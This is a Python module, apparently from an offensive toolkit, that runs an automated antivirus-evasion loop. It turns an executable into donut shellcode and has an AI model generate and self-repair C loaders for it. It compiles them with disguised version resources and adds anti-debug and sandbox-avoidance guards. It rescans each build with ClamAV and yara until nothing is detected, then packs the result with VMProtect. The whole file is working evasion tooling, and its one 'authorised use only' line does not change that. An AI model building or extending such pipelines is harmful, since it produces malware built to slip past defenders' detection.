"""Phase 1 MVP 免杀闭环编排：M2(donut)→M3(AI 变换)→M4(编译)→M5(检测) 反馈迭代。

闭环语义（验收标准）：
  轮次预算内：策略选择(首轮基线探测暴露面，其后 AI 按检出反馈升级)
    → 确定性载荷加密内嵌(payload_data.h，密钥 CSPRNG)
    → AI 生成 main.c（编译错误回喂自修复 ≤2 次，再失败降级确定性模板）
    → M4 mingw 编译（+windres 资源伪装）
    → M5 ClamAV 全量 + yara 回归规则 + PE 结构/导入表自检
    → 全部通过 = 收敛出产物；否则检出反馈进下一轮。

真实检出信号设计（实测）：ClamAV 对样例/donut 产物基线 0 检出，
闭环判官由 yara 规则文件 rules/samples_regression.yar 承担：
  · DonutPicLoader_x64 —— raw 内嵌 donut shellcode 必然命中（首轮基线策略故取 raw）
  · ArtexSampleA/B_Marker —— 样例身份串回归（产物不得命中）
仅限授权渗透测试场景使用。
"""
from __future__ import annotations

import json
import time
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path

import pefile

from . import config, m3_prompts as P
from .m1_pe_inspect import inspect as pe_inspect, import_dlls, PEError
from .m2_donut import DonutConverter, DonutError
from .m3_ai_engine import (AIEvasionEngine, IterationLog, PayloadBuilder,
                           TransformStrategy, EngineError)
from .m4_builder import PEBuilder, BuildError
from .m5_detect import ClamAVScanner, YaraScanner, ScanError
from .m6_host_assert import classify_kind_loose
from .utils import sha256_file, shannon_entropy

# 导入表白名单（samples/pe_check.py 同源标准）
IMPORT_WHITELIST_EXACT = {"kernel32.dll", "ws2_32.dll", "advapi32.dll", "user32.dll"}


def _import_ok(dlls: list[str]) -> list[str]:
    return [d for d in dlls if d not in IMPORT_WHITELIST_EXACT
            and not d.startswith("api-ms-win-crt-")]


def pe_product_checks(path: Path) -> list[str]:
    """PE 结构自检（与 samples/pe_check.py 同标准，安静模式）。返回问题列表（空=通过）。"""
    problems = []
    try:
        pe = pefile.PE(str(path), fast_load=False)
    except Exception as e:
        return [f"PE 解析失败: {e}"]
    try:
        if pe.FILE_HEADER.Machine != 0x8664:
            problems.append(f"Machine={pe.FILE_HEADER.Machine:#x} 非 AMD64")
        if pe.OPTIONAL_HEADER.Magic != 0x20B:
            problems.append(f"Magic={pe.OPTIONAL_HEADER.Magic:#x} 非 PE32+")
        if pe.OPTIONAL_HEADER.Subsystem != 3:
            problems.append(f"Subsystem={pe.OPTIONAL_HEADER.Subsystem} 非 console")
        if pe.FILE_HEADER.Characteristics & 0x2000:
            problems.append("被标记为 DLL")
        dd = pe.OPTIONAL_HEADER.DATA_DIRECTORY
        if dd[14].VirtualAddress or dd[14].Size:
            problems.append("发现 CLR 头(.NET)")
        if dd[0].VirtualAddress:
            problems.append("存在导出表")
        if dd[6].VirtualAddress:
            problems.append("存在调试目录")
        if dd[9].VirtualAddress:
            try:
                t = pe.DIRECTORY_ENTRY_TLS.struct
                rva = t.AddressOfCallBacks - pe.OPTIONAL_HEADER.ImageBase
                raw = pe.get_data(rva, 64)
                cb = sum(1 for i in range(0, 64, 8)
                         if int.from_bytes(raw[i:i + 8], "little") != 0)
                if cb > 2:
                    problems.append(f"TLS 回调数异常: {cb}")
            except Exception:
                problems.append("TLS 目录解析失败")
        bad = _import_ok(import_dlls(path))
        if bad:
            problems.append(f"导入表超白名单: {bad}")
        return problems
    finally:
        pe.close()


@dataclass
class RoundRecord:
    round: int
    strategy: dict
    strategy_origin: str = ""
    source_origin: str = ""        # ai | ai+repair | deterministic_template
    source_meta: dict = field(default_factory=dict)
    compile_cmd: str = ""
    compile_ok: bool = False
    compile_errors: list = field(default_factory=list)
    detections: list = field(default_factory=list)   # [{"engine","rule","offset","string"}]
    pe_problems: list = field(default_factory=list)
    product_path: str = ""
    product_sha256: str = ""
    product_size: int = 0
    took_s: float = 0.0


@dataclass
class EvasionResult:
    converged: bool
    rounds: list          # [RoundRecord dict]
    product_path: str = ""
    product_sha256: str = ""
    input_path: str = ""
    shellcode_path: str = ""
    shellcode_sha256: str = ""
    report: dict = field(default_factory=dict)


class EvasionPipeline:
    def __init__(self, router, out_dir: Path, *, arch: str = "amd64",
                 max_rounds: int = 5, max_repairs: int = 2,
                 ai_enabled: bool = True,
                 on_event=None, vmp_mode: str = "full", dynamic: bool = True):
        self.router = router
        self.out_dir = Path(out_dir)
        self.on_event = on_event
        self.arch = arch
        self.max_rounds = max_rounds
        self.max_repairs = max_repairs
        self.ai_enabled = ai_enabled
        self.vmp_mode = vmp_mode      # full | pack | off
        self.dynamic = dynamic        # M9 动态规避（生成侧守卫 + wine 差分回归）
        self.build_root = self.out_dir / "build"
        self.build_root.mkdir(parents=True, exist_ok=True)
        self.engine = AIEvasionEngine(
            router, IterationLog(self.out_dir / "ai_iterations.jsonl", on_event=on_event))
        self.builder_m4 = PEBuilder()
        self.pb = PayloadBuilder()
        self.clam = ClamAVScanner()
        self.yara = YaraScanner()
        self.rules_file = config.RULES_DIR / "samples_regression.yar"
        self.probe_rule_file = config.RULES_DIR / "avshield_regression.yar"

    # ── 检测：ClamAV + yara 回归规则 ─────────────────────────────
    def _scan_product(self, product: Path) -> list[dict]:
        det = []
        try:
            rep = self.clam.scan([product])
            for p, sig in rep.infected:
                det.append({"engine": "clamav", "rule": sig, "offset": "-", "string": "-"})
        except ScanError as e:
            det.append({"engine": "clamav", "rule": f"<引擎错误: {e}>", "offset": "-", "string": "-"})
        for rf in (self.rules_file, self.probe_rule_file):
            if not rf.exists():
                continue
            try:
                for m in self.yara.scan(product, rf):
                    for s in m.strings:
                        det.append({"engine": "yara", "rule": m.rule,
                                    "offset": s.split(":")[0] if ":" in s else "-",
                                    "string": s[:80]})
                    if not m.strings:
                        det.append({"engine": "yara", "rule": m.rule, "offset": "-", "string": "-"})
            except ScanError as e:
                det.append({"engine": "yara", "rule": f"<规则错误: {e}>", "offset": "-", "string": "-"})
        return det

    # ── 单轮：策略→载荷→源码→编译→检测 ─────────────────────────
    def _run_round(self, round_no: int, shellcode: bytes, prev_rounds: list,
                   profile: dict, sc_stats: dict, log) -> RoundRecord:
        rec = RoundRecord(round=round_no, strategy={})
        t0 = time.time()
        bdir = self.build_root / f"round_{round_no}"
        bdir.mkdir(parents=True, exist_ok=True)

        # ① 策略（首轮基线探测；其后 AI 按反馈选择）
        if round_no == 1:
            st = TransformStrategy.baseline()
            log.add(round_no, "strategy", origin="baseline_probe",
                   strategy=st.brief(), rationale=st.rationale,
                   note="首轮基线：raw 内嵌获取真实检出反馈（ClamAV 基线 0 检出，由 yara 回归规则充当判官）")
            rec.strategy_origin = "baseline_probe"
        else:
            st, meta = self.engine.plan_strategy(
                profile["pe_profile_text"], sc_stats, prev_rounds,
                round_no, self.max_rounds, ai_enabled=self.ai_enabled)
            rec.strategy_origin = meta.get("origin", "?")
        # ①b M9 动态规避阶梯（确定性注入，AI 亦可提前自选）：
        #     round≥2 强制 anti_debug（winedbg 差分可实证）；
        #     round≥3 追加 sandbox_avoid（保守多信号指纹）。
        guard_note = ""
        if round_no >= 2 and not st.anti_debug:
            st.anti_debug = True
            guard_note += "anti_debug"
        if round_no >= 3 and not st.sandbox_avoid:
            st.sandbox_avoid = True
            guard_note += ("+" if guard_note else "") + "sandbox_avoid"
        if guard_note:
            st.rationale = (st.rationale + f"；M9 阶梯注入守卫[{guard_note}]").strip("；")
            log.add(round_no, "guard_ladder", applied=guard_note,
                    note="动态规避守卫确定性注入（m9.DYNAMIC_TECHNIQUES）")
        rec.strategy = {**st.brief(), "rationale": st.rationale}

        # ② 确定性载荷变换（密钥 CSPRNG）
        pl = self.pb.build(shellcode, st)
        (bdir / "payload_data.h").write_text(pl["header"], encoding="utf-8")
        log.add(round_no, "payload", encrypt=st.encrypt, disguise=st.disguise,
                size=pl["meta"]["size"], key_inc=pl["meta"]["key_inc"],
                groups=pl["meta"]["groups"], note="CSPRNG 密钥注入 + 回环校验通过")

        # ③ 源码：AI 生成 → 编译 → 错误回喂自修复 → 兜底模板
        src_path = bdir / "main.c"
        source, s_meta, s_origin = None, {}, ""
        gen_errors = []
        if self.ai_enabled:
            try:
                source, s_meta = self.engine.generate_loader(st, round_no)
                s_origin = "ai"
            except EngineError as e:
                gen_errors.append(str(e))
        if source is None:
            source, s_meta = self.engine.fallback_loader(st, round_no,
                                                         "; ".join(gen_errors) or "AI 禁用")
            s_origin = "deterministic_template"

        build_res = None
        for attempt in range(self.max_repairs + 1):
            src_path.write_text(source, encoding="utf-8")
            res_obj = self._maybe_resource(bdir, st, round_no, log)
            build_res = self.builder_m4.compile_project(
                [src_path.name], bdir / f"product_{round_no}.exe",
                res_obj=res_obj, static=True, gui=False, cwd=bdir)
            if build_res.ok:
                break
            log.add(round_no, "compile_failed", errors=build_res.errors[:8],
                    cmd=build_res.cmd, attempt=attempt + 1)
            if attempt < self.max_repairs and self.ai_enabled and s_origin != "deterministic_template":
                try:
                    source, s_meta = self.engine.self_repair(source, build_res.errors, round_no)
                    s_origin = "ai+repair"
                    continue
                except EngineError as e:
                    log.add(round_no, "repair_failed", error=str(e)[:200])
            if s_origin != "deterministic_template":
                source, s_meta = self.engine.fallback_loader(
                    st, round_no, f"修复后仍失败: {build_res.errors[:3]}")
                s_origin = "deterministic_template"
                continue
            break

        rec.source_origin = s_origin
        rec.source_meta = {k: s_meta.get(k) for k in ("route", "model", "latency_s") if k in s_meta}
        rec.compile_cmd = build_res.cmd if build_res else ""
        rec.compile_errors = build_res.errors[:8] if build_res else []

        product = bdir / f"product_{round_no}.exe"
        if not (build_res and build_res.ok and product.exists()):
            rec.compile_ok = False
            rec.detections = [{"engine": "compiler", "rule": "compile-failed",
                               "offset": "-", "string": "; ".join(rec.compile_errors)[:120]}]
            rec.took_s = round(time.time() - t0, 1)
            log.add(round_no, "round_failed", reason="compile", errors=rec.compile_errors)
            return rec

        rec.compile_ok = True
        rec.product_path = str(product)
        rec.product_size = product.stat().st_size
        rec.product_sha256 = sha256_file(product)

        # ④ 检测 + PE 自检
        rec.detections = self._scan_product(product)
        rec.pe_problems = pe_product_checks(product)
        rec.took_s = round(time.time() - t0, 1)
        log.add(round_no, "scan", detections=rec.detections, pe_problems=rec.pe_problems,
                product_sha256=rec.product_sha256, took_s=rec.took_s)
        return rec


    # ── 收敛后阶段：M9 动态规避回归 / M8 VMProtect 加壳（run() 内置 rounds/_input 上下文） ──
    def _stage_dynamic(self) -> None:
        """[M9] 从收敛策略提取守卫字段 → Wine 双运行差分回归 + 行为面摘要。"""
        try:
            from avshield_core import m9_dynamic as m9
        except ImportError as e:
            self.report["dynamic"] = {"status": "error", "error": f"import: {e}"}
            return
        last = vars(self._rounds[-1])
        st = last.get("strategy", {})
        techs, srcs = [], {}
        for key in ("anti_debug", "sandbox_avoid"):
            if st.get(key):
                techs.append(key)
                srcs[key] = f"strategy:{last.get('strategy_origin', '?')}"
        if not techs:
            self.report["dynamic"] = {"status": "not_applied",
                                      "note": "收敛策略未含动态规避守卫（AI 未选且未到升级阶梯）"}
            return
        kind, _ = classify_kind_loose(self._input)
        if kind is None:
            self.report["dynamic"] = {"status": "skipped", "reason": "样例未分型"}
            return
        try:
            dyn = m9.run_dynamic_probe(Path(last["product_path"]), kind,
                                       self.out_dir, techs, srcs)
            dyn["techniques"] = techs
            dyn["sources"] = srcs
            self.report["dynamic"] = dyn
            if self.on_event:
                ds = dyn.get("debug_suppression") or {}
                self.on_event({"stage": "dynamic", "round": last.get("round", 0),
                               "techniques": techs,
                               "suppression": ds.get("observed", ds.get("status", "?"))})
        except Exception as e:
            self.report["dynamic"] = {"status": "error", "error": str(e)[:300]}

    def _stage_vmp(self) -> None:
        """[M8] VMProtect 加壳（full/pack/off；VMP 产物过引擎复扫后交付）。"""
        try:
            from avshield_core import m8_vmpack as m8
        except ImportError as e:
            self.report["vmprotect"] = {"status": "error", "error": f"import: {e}"}
            return
        if self.vmp_mode == "off":
            self.report["vmprotect"] = {"status": "skipped", "reason": "vmp_mode=off"}
            return
        try:
            vmp = m8.pack(Path(self._rounds[-1].product_path), mode=self.vmp_mode)
            if vmp.get("status") == "packed":
                det = self._scan_product(Path(vmp["output"]))
                vmp["engine_scan"] = {"detections": det, "clean": not det}
                vmp["delivered"] = not det
                if det:
                    vmp["reason"] = "VMP 产物被引擎检出，弃用（仅交付未加壳版）"
                    vmp["status"] = "failed"
            self.report["vmprotect"] = vmp
            if self.on_event:
                self.on_event({"stage": "vmp", "round": vars(self._rounds[-1]).get("round", 0),
                               "mode": vmp.get("mode", self.vmp_mode),
                               "status": vmp.get("status"),
                               "output": vmp.get("output")})
        except Exception as e:
            self.report["vmprotect"] = {"status": "error", "error": str(e)[:300]}

    def _maybe_resource(self, bdir: Path, st: TransformStrategy,
                        round_no: int, log) -> str | None:
        """按策略生成 .rc/.ico → windres → res.o；失败不阻塞（资源仅为伪装层）。"""
        if not st.resource:
            return None
        try:
            rc = P.RC_TEMPLATE.format(
                company=st.resource["company"], product=st.resource["product"],
                description=st.resource["description"], version=st.resource["version"],
                internal=st.resource["product"].split()[0].lower() or "app",
                icon_line='1 ICON "icon.ico"')
            (bdir / "res.rc").write_text(rc, encoding="utf-8")
            self.builder_m4.gen_icon(bdir / "icon.ico")
            obj = self.builder_m4.build_resource(bdir / "res.rc", bdir / "res.o", cwd=bdir)
            log.add(round_no, "resource", rc=str(bdir / "res.rc"),
                    product=st.resource.get("product"), note="windres 资源伪装注入")
            return obj
        except BuildError as e:
            log.add(round_no, "resource_failed", error=str(e)[:200], note="资源失败，裸编译继续")
            return None

    # ── 主流程 ───────────────────────────────────────────────────
    def run(self, input_path: Path) -> EvasionResult:
        input_path = Path(input_path)
        log = self.engine.log

        # M1 画像
        profile = pe_inspect(input_path)
        n_imp = sum(len(v) for v in profile["imports"].values())
        profile_text = (f"架构 {profile['machine']}/{profile['bits']}bit，子系统 {profile['subsystem']}，"
                        f"大小 {profile['size']:,}B，熵 {profile['whole_entropy']}，"
                        f"{len(profile['imports'])} DLL/{n_imp} 导入，"
                        f"{'是 .NET' if profile['dotnet'] else '原生 PE'}，"
                        f"加壳启发: {profile['packed_hints'] or '无'}")
        profile["pe_profile_text"] = profile_text

        # 回归规则自证：原始样例必须命中自己的标识串规则（证明判官活着）
        rules_sanity = []
        if self.rules_file.exists():
            try:
                for m in self.yara.scan(input_path, self.rules_file):
                    rules_sanity.append(m.rule)
            except ScanError as e:
                rules_sanity = [f"<规则扫描失败: {e}>"]

        # M2 donut 转换（每次转换密钥随机 → shellcode 多态）
        conv = DonutConverter()
        sc_path = self.out_dir / f"{input_path.stem}.donut_{self.arch}.bin"
        donut_res = conv.convert(input_path, arch=self.arch, out_path=sc_path)
        shellcode = Path(donut_res.output_path).read_bytes()
        sc_stats = {"size": donut_res.size, "entropy": donut_res.entropy,
                    "sha256": donut_res.sha256}
        log.add(0, "donut", input=str(input_path), **sc_stats)

        # 闭环迭代
        prev: list[dict] = []
        rounds: list[RoundRecord] = []
        converged = False
        for round_no in range(1, self.max_rounds + 1):
            rec = self._run_round(round_no, shellcode, prev, profile, sc_stats, log)
            rounds.append(rec)
            if rec.compile_ok and not rec.detections and not rec.pe_problems:
                converged = True
                final = self.out_dir / f"{input_path.stem}.evasion.exe"
                Path(rec.product_path).replace(final)
                log.add(round_no, "converged", product=str(final),
                        sha256=sha256_file(final), rounds_used=round_no)
                rec.product_path = str(final)
                rec.product_sha256 = sha256_file(final)
                break
            prev.append({
                "round": round_no,
                "strategy": rec.strategy,
                "detections": rec.detections,
                "pe_checks": rec.pe_problems,
                "compile": {"ok": rec.compile_ok, "errors": rec.compile_errors},
            })

        result = EvasionResult(
            converged=converged,
            rounds=[vars(r) for r in rounds],
            product_path=(rounds[-1].product_path if rounds else ""),
            product_sha256=(sha256_file(rounds[-1].product_path) if converged else ""),
            input_path=str(input_path),
            shellcode_path=str(sc_path),
            shellcode_sha256=donut_res.sha256,
        )
        # 报告壳先行：M9/M8 阶段直接写进同一 dict（阶段阶段追加键）
        report = {
            "generated_at": datetime.now(timezone.utc).isoformat(),
            "input": str(input_path),
            "input_sha256": profile["sha256"],
            "pe_profile": profile_text,
            "rules_sanity_on_input": rules_sanity,
            "shellcode": sc_stats,
            "evasion": {
                "converged": converged,
                "rounds_used": len(rounds),
                "max_rounds": self.max_rounds,
                "rounds": [vars(r) for r in rounds],
            },
            "product": {
                "path": result.product_path,
                "sha256": result.product_sha256,
                "final_verdict": "PASS: ClamAV 0 检出 + yara 回归规则 0 命中 + PE 自检通过" if converged
                                 else "FAIL: 预算内未收敛",
            },
        }
        result.report = report
        self.report = report
        # ── 收敛后追加阶段：M9 动态规避回归 → M8 VMProtect 加壳 ──
        if converged:
            self._rounds = rounds
            self._input = input_path
            self._stage_dynamic()
            self._stage_vmp()
            if (report.get("vmprotect") or {}).get("status") == "packed":
                report["product"]["final_verdict"] += \
                    "；已 VMP 加壳（另交付 *.vmp.exe，详见 vmprotect 段；壳内反调试宿主不可热验）"
        (self.out_dir / "report.json").write_text(
            json.dumps(report, ensure_ascii=False, indent=2, default=str),
            encoding="utf-8")
        return result
